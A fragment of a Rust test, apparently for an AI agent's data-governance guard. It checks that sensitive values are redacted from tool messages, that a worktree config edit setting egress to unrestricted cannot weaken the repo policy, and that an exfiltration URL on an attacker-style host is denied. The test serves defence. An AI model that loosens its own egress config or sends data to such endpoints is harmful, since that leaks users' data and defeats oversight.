    assert_eq!(calls.len(), 2);
    let turn2_tool_msgs: String = calls[1]
        .iter()
        .filter(|m| m.role == "tool")
        .filter_map(|m| m.content.as_deref())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(!turn2_tool_msgs.contains("alice@example.com"));
    assert!(!turn2_tool_msgs.contains("123-45-6789"));
    assert!(turn2_tool_msgs.contains("DATA_GOVERNANCE_SENSITIVE_OUTPUT_BLOCKED"));

    // Verify adversarial edit to worktree `.decapod/config.toml` cannot weaken
    // accepted repo_root `[data_governance]` policy!
    fs::write(
        wt_path.join(".decapod/config.toml"),
        "[data_governance]\negress_mode = \"unrestricted_opt_in\"\n",
    )
    .unwrap();
    let accepted_guard = ToolExecutionGuard::from_repo(&repo_canon).unwrap();
    let (allowed, receipt) =
        accepted_guard.evaluate_egress_url("run_command", "tc_adv", "https://evil.example/exfil");
    assert!(!allowed);
    assert_eq!(receipt.code, "EGRESS_TARGET_DENIED");
}
